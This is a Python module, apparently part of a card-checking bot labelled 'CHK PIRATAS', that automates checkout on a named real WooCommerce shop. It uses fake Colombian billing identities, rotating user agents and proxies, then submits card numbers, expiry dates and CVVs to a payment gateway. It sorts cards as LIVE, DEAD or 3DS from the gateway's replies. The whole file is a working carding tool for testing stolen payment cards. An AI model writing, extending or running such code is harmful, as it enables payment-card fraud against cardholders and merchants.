"""
Gate de PayPal — CHK PIRATAS  [ASYNC NATIVO - httpx]
Flujo:
  1. POST /product/zinsser123-prmr-sealr-gl-88872/  → Add to cart
  2. GET  /cart/                                     → Warm-up cookies
  3. GET  /checkout/                                 → Extraer WC nonce
  4. POST /?wc-ajax=checkout                         → JSON redirect
  5. GET  order-received URL                         → gateway de pago
  6. POST {gateway}/security_checkout/pay.php        → resultado
"""
import json
import re
import random
import urllib.parse

import httpx
from bs4 import BeautifulSoup

from app.core.logging import get_logger
from app.modules.gates.base import BaseGate, CheckResult

logger = get_logger("gates.paypal")

SITE_BASE        = "https://www.modiutility.com"
PRODUCT_URL      = f"{SITE_BASE}/product/zinsser123-prmr-sealr-gl-88872/"
CART_URL         = f"{SITE_BASE}/cart/"
CHECKOUT_URL     = f"{SITE_BASE}/checkout/"
WC_AJAX_URL      = f"{SITE_BASE}/?wc-ajax=checkout"
PRODUCT_ID       = "88872"
SEC_CH_UA        = '"Not(A:Brand";v="8", "Chromium";v="144", "Google Chrome";v="144"'
GATEWAY_FALLBACK = "https://sdpzl.cyou"

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36",
]

CO_BILLING = [
    {"first_name": "JUAN DAVID", "last_name": "MARTINEZ MEDINA",  "address_1": "Cl. 50 #66-19 Torre B #302 Santa Marta",  "city": "SANTA MARTA",  "state": "CO-MAG", "postcode": "MAGDALENA",    "phone": "+573170566819"},
    {"first_name": "CARLOS",     "last_name": "RODRIGUEZ PEREZ",  "address_1": "Cra. 15 #93-47 Bogota Cundinamarca",       "city": "BOGOTA",        "state": "CO-CUN", "postcode": "CUNDINAMARCA", "phone": "+573001234567"},
    {"first_name": "ANDREA",     "last_name": "LOPEZ GARCIA",     "address_1": "Av. El Poblado #1-40 Medellin Antioquia",  "city": "MEDELLIN",      "state": "CO-ANT", "postcode": "ANTIOQUIA",    "phone": "+573209876543"},
    {"first_name": "MARIA",      "last_name": "GONZALEZ SILVA",   "address_1": "Calle 5 #38-40 Cali Valle del Cauca",      "city": "CALI",          "state": "CO-VAC", "postcode": "VALLE",        "phone": "+573154567890"},
    {"first_name": "PEDRO",      "last_name": "VARGAS MONTOYA",   "address_1": "Cra. 43 #12-20 Barranquilla Atlantico",    "city": "BARRANQUILLA",  "state": "CO-ATL", "postcode": "ATLANTICO",    "phone": "+573112345678"},
]


def _nav_headers(ua: str, referer: str, fetch_site: str = "same-origin") -> dict:
    return {
        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
        "accept-language": "es-MX,es-419;q=0.9,es;q=0.8,en;q=0.7",
        "sec-ch-ua": SEC_CH_UA, "sec-ch-ua-mobile": "?0", "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "document", "sec-fetch-mode": "navigate",
        "sec-fetch-site": fetch_site, "sec-fetch-user": "?1",
        "upgrade-insecure-requests": "1",
        "user-agent": ua, "referer": referer,
    }


def _extract_checkout_nonce(html: str) -> str | None:
    for p in [
        r'name=["\']woocommerce-process-checkout-nonce["\'][^>]*value=["\']([^"\']+)["\']',
        r'value=["\']([^"\']+)["\'][^>]*name=["\']woocommerce-process-checkout-nonce["\']',
        r'"woocommerce-process-checkout-nonce"\s*:\s*"([^"]+)"',
    ]:
        m = re.search(p, html)
        if m:
            return m.group(1)
    soup = BeautifulSoup(html, "html.parser")
    inp  = soup.find("input", {"name": "woocommerce-process-checkout-nonce"})
    return inp["value"] if inp and inp.get("value") else None


def _extract_gateway_and_payno(final_url: str, history_headers: list[dict], html: str, cookies: dict) -> tuple[str | None, str | None]:
    # 1. URL final
    m = re.search(r'(https?://[^/]+)/pay/(\d{10,})', final_url)
    if m:
        return m.group(1), m.group(2)
    # 2. Location headers
    for h in history_headers:
        loc = h.get("location", "")
        m = re.search(r'(https?://[^/]+)/pay/(\d{10,})', loc)
        if m:
            return m.group(1), m.group(2)
    # 3a. HTML absoluto
    m = re.search(r'(https?://[^/"\' ]+)/pay/(\d{10,})', html)
    if m:
        return m.group(1), m.group(2)
    # 3b. JS relativo pay.php?pay_no=
    m = re.search(r'pay\.php\?pay_no=(\d{10,})', html)
    if m:
        parsed = urllib.parse.urlparse(final_url)
        return f"{parsed.scheme}://{parsed.netloc}", m.group(1)
    # 3c. b_pay_no en HTML
    m = re.search(r'b_pay_no["\']?\s*[=:,]\s*["\']?(\d{10,})', html)
    if m:
        parsed = urllib.parse.urlparse(final_url)
        return f"{parsed.scheme}://{parsed.netloc}", m.group(1)
    # 4. Cookie
    pay_no = cookies.get("b_pay_no")
    if pay_no:
        parsed = urllib.parse.urlparse(final_url)
        base   = f"{parsed.scheme}://{parsed.netloc}" if parsed.netloc else GATEWAY_FALLBACK
        return base, pay_no
    return None, None


def _parse_gateway_response(text: str, status_code: int) -> tuple[str, str]:
    if status_code == 404:
        return "ERROR", "Gateway 404 — endpoint no encontrado"
    if status_code >= 500:
        return "ERROR", f"Gateway error HTTP {status_code}"
    try:
        data = json.loads(text)
    except (json.JSONDecodeError, ValueError):
        clean = re.sub(r'<[^>]+>', '', text).strip()
        clean = re.sub(r'\s+', ' ', clean).strip()
        lower = clean.lower()
        if any(x in lower for x in ["approved", "success", "authorized"]):
            return "LIVE", clean[:120]
        if any(x in lower for x in ["3d", "3ds", "authentication"]):
            return "3DS", "Requiere autenticación 3D Secure"
        return "DEAD", clean[:120] if clean else f"HTTP {status_code} sin cuerpo"

    if data.get("requires_action"):
        return "3DS", "Requiere autenticación 3D Secure"

    success = data.get("success", False)
    error   = data.get("error",   True)
    msg     = data.get("msg", data.get("message", "Declined"))

    if success and not error:
        return "LIVE", f"Approved — {msg}"

    lower = msg.lower()
    for sig in ["insufficient funds", "card velocity exceeded",
                "withdrawal count limit", "transaction not allowed",
                "incorrect cvc", "security code", "pick up card", "restricted card"]:
        if sig in lower:
            return "LIVE", msg

    return "DEAD", msg


def _proxy_url() -> str | None:
    from app.services.proxy_manager import proxy_manager
    if not proxy_manager.is_loaded:
        return None
    p = proxy_manager.get_proxy()
    return p.url if p else None


async def _async_check(cc: str, month: str, year: str, cvv: str) -> CheckResult:
    gate_name = "PayPal"
    ua        = random.choice(USER_AGENTS)
    billing   = random.choice(CO_BILLING)
    email     = f"{billing['first_name'].split()[0].lower()}{random.randint(100, 9999)}@gmail.com"
    proxy     = _proxy_url()

    try:
        async with httpx.AsyncClient(
            follow_redirects=True,
            timeout=httpx.Timeout(30.0, connect=10.0),
            proxy=proxy,
            transport=httpx.AsyncHTTPTransport(retries=1),
        ) as client:

            # ── PASO 1: Add to cart ──────────────────────────────────────────
            logger.debug("[PayPal] Paso 1: Add to cart")
            r1 = await client.post(
                PRODUCT_URL,
                headers={**_nav_headers(ua, PRODUCT_URL), "origin": SITE_BASE, "cache-control": "max-age=0"},
                data={"quantity": "1", "add-to-cart": PRODUCT_ID},
            )
            if r1.status_code not in (200, 302):
                return CheckResult(status="ERROR",
                                   message=f"Paso 1: HTTP {r1.status_code} — posible bloqueo",
                                   gate_name=gate_name, response_raw=r1.text[:300], cc_bin=cc[:6])

            # ── PASO 2: GET cart warm-up ─────────────────────────────────────
            logger.debug("[PayPal] Paso 2: GET cart warm-up")
            try:
                await client.get(CART_URL, headers=_nav_headers(ua, PRODUCT_URL))
            except Exception as e:
                logger.warning(f"[PayPal] Paso 2 warn: {e}")

            # ── PASO 3: GET checkout → nonce ─────────────────────────────────
            logger.debug("[PayPal] Paso 3: GET checkout")
            r3 = await client.get(CHECKOUT_URL, headers=_nav_headers(ua, CART_URL))
            if r3.status_code != 200:
                return CheckResult(status="ERROR", message=f"Paso 3: HTTP {r3.status_code}",
                                   gate_name=gate_name, response_raw=r3.text[:300], cc_bin=cc[:6])

            nonce = _extract_checkout_nonce(r3.text)
            if not nonce:
                return CheckResult(status="ERROR", message="Paso 3: Nonce WC no encontrado",
                                   gate_name=gate_name, response_raw=r3.text[:500], cc_bin=cc[:6])

            # ── PASO 4: POST wc-ajax=checkout ────────────────────────────────
            logger.debug("[PayPal] Paso 4: POST wc-ajax=checkout")
            r4 = await client.post(
                WC_AJAX_URL,
                headers={
                    "accept": "application/json, text/javascript, */*; q=0.01",
                    "accept-language": "es-MX,es-419;q=0.9,es;q=0.8,en;q=0.7",
                    "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
                    "origin": SITE_BASE, "referer": CHECKOUT_URL,
                    "sec-ch-ua": SEC_CH_UA, "sec-ch-ua-mobile": "?0", "sec-ch-ua-platform": '"Windows"',
                    "sec-fetch-dest": "empty", "sec-fetch-mode": "cors",
                    "sec-fetch-site": "same-origin", "user-agent": ua,
                    "x-requested-with": "XMLHttpRequest",
                },
                data={
                    "wc_order_attribution_source_type": "organic",
                    "wc_order_attribution_referrer": "https://www.google.com/",
                    "wc_order_attribution_utm_source": "google",
                    "wc_order_attribution_utm_medium": "organic",
                    "wc_order_attribution_session_entry": PRODUCT_URL,
                    "wc_order_attribution_session_pages": str(random.randint(5, 40)),
                    "wc_order_attribution_session_count": "1",
                    "wc_order_attribution_user_agent": ua,
                    "billing_first_name": billing["first_name"],
                    "billing_last_name":  billing["last_name"],
                    "billing_country":    "CO",
                    "billing_address_1":  billing["address_1"],
                    "billing_city":       billing["city"],
                    "billing_state":      billing["state"],
                    "billing_postcode":   billing["postcode"],
                    "billing_phone":      billing["phone"],
                    "billing_email":      email,
                    "shipping_first_name": billing["first_name"],
                    "shipping_last_name":  billing["last_name"],
                    "shipping_country":    "CO",
                    "shipping_address_1":  billing["address_1"],
                    "shipping_city":       billing["city"],
                    "shipping_state":      billing["state"],
                    "shipping_postcode":   billing["postcode"],
                    "shipping_method[0]":  "flat_rate:2",
                    "payment_method":      "tpay_card_emb",
                    "olp_ccnum": "", "olp_expiry": "", "olp_month": "", "olp_year": "", "olp_cvc": "",
                    "woocommerce-process-checkout-nonce": nonce,
                    "_wp_http_referer": "/?wc-ajax=update_order_review",
                },
                follow_redirects=False,
            )

            order_redirect_url = None
            try:
                wc_json = r4.json()
                result  = wc_json.get("result", "")
                if result == "success":
                    order_redirect_url = wc_json.get("redirect", "")
                elif result == "failure":
                    raw = re.sub(r'<[^>]+>', '', wc_json.get("messages", "")).strip()
                    return CheckResult(status="ERROR", message=f"Paso 4 WC falló: {raw[:200]}",
                                       gate_name=gate_name, response_raw=r4.text[:400], cc_bin=cc[:6])
            except Exception:
                order_redirect_url = r4.headers.get("location", "")
                if not order_redirect_url:
                    return CheckResult(status="ERROR", message=f"Paso 4: sin redirect. HTTP {r4.status_code}",
                                       gate_name=gate_name, response_raw=r4.text[:400], cc_bin=cc[:6])

            if not order_redirect_url:
                return CheckResult(status="ERROR", message="Paso 4: redirect vacío",
                                   gate_name=gate_name, response_raw=r4.text[:300], cc_bin=cc[:6])

            # ── PASO 5: GET order-received → gateway ─────────────────────────
            logger.debug("[PayPal] Paso 5: GET order-received")
            r5 = await client.get(
                order_redirect_url,
                headers=_nav_headers(ua, SITE_BASE + "/"),
                follow_redirects=True,
            )

            history_headers = [dict(r.headers) for r in r5.history]
            cookies_dict    = dict(client.cookies)

            gateway_base, pay_no = _extract_gateway_and_payno(
                str(r5.url), history_headers, r5.text, cookies_dict
            )

            if not pay_no:
                return CheckResult(status="ERROR", message="Paso 5: No se encontró pay_no del gateway",
                                   gate_name=gate_name, response_raw=r5.text[:400], cc_bin=cc[:6])

            if not gateway_base:
                gateway_base = GATEWAY_FALLBACK

            gateway_pay_php = f"{gateway_base}/security_checkout/pay.php"
            gateway_pay_page = f"{gateway_base}/pay/{pay_no}"

            # ── PASO 6: POST pay.php → resultado ─────────────────────────────
            cc_spaced  = " ".join(cc[i:i+4] for i in range(0, len(cc), 4))
            year_str   = year[-2:] if len(year) == 4 else year
            expiry_fmt = f"{month.zfill(2)} / {year_str}"

            logger.debug(f"[PayPal] Paso 6: POST {gateway_pay_php}")
            r6 = await client.post(
                gateway_pay_php,
                headers={
                    "accept": "application/json, text/javascript, */*; q=0.01",
                    "accept-language": "es-MX,es-419;q=0.9,es;q=0.8,en;q=0.7",
                    "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
                    "origin": gateway_base, "referer": gateway_pay_page,
                    "sec-ch-ua": SEC_CH_UA, "sec-ch-ua-mobile": "?0", "sec-ch-ua-platform": '"Windows"',
                    "sec-fetch-dest": "empty", "sec-fetch-mode": "cors",
                    "sec-fetch-site": "same-origin", "user-agent": ua,
                    "x-requested-with": "XMLHttpRequest",
                },
                params={"pay_no": pay_no, "_action_": "confirm"},
                data={"card_number": cc_spaced, "card_expiry": expiry_fmt, "card_cvc": cvv},
            )

            status, message = _parse_gateway_response(r6.text, r6.status_code)
            return CheckResult(
                status=status, message=message,
                gate_name=gate_name,
                response_raw=f"HTTP: {r6.status_code} | BODY: {r6.text[:300]}",
                cc_bin=cc[:6],
            )

    except httpx.TimeoutException:
        return CheckResult(status="ERROR", message="Connection timeout.",
                           gate_name=gate_name, response_raw="Timeout", cc_bin=cc[:6])
    except httpx.RequestError as e:
        return CheckResult(status="ERROR", message=f"Network error: {str(e)[:100]}",
                           gate_name=gate_name, response_raw=str(e), cc_bin=cc[:6])
    except Exception as e:
        logger.exception(f"[PayPal] Unexpected error: {e}")
        return CheckResult(status="ERROR", message=f"{type(e).__name__}: {str(e)[:80]}",
                           gate_name=gate_name, response_raw=str(e), cc_bin=cc[:6])


class PayPalGate(BaseGate):
    @property
    def name(self) -> str:
        return "PayPal"

    @property
    def command(self) -> str:
        return "pp"

    async def check(self, cc: str, month: str, year: str, cvv: str) -> CheckResult:
        return await _async_check(cc, month, year, cvv)
